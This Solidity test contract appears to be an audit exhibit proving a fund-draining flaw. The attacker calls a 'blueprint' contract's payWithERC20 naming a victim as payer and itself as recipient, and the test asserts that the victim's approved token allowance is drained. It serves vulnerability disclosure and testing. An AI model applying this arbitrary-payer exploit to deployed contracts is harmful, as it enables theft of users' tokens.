// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_442_L00_r1 is ExhibitHarness {
    address constant VICTIM = address(0xCAFE);
    address constant ATTACKER = address(0xBEEF);
    uint256 constant AMOUNT = 1000e18;

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        _prepareVictimAllowance();

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), AMOUNT, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), AMOUNT, "attacker did not drain allowance");
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim balance not drained");
    }

    function _prepareVictimAllowance() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), AMOUNT);

        mockToken.mint(VICTIM, AMOUNT);

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), AMOUNT);
    }
}
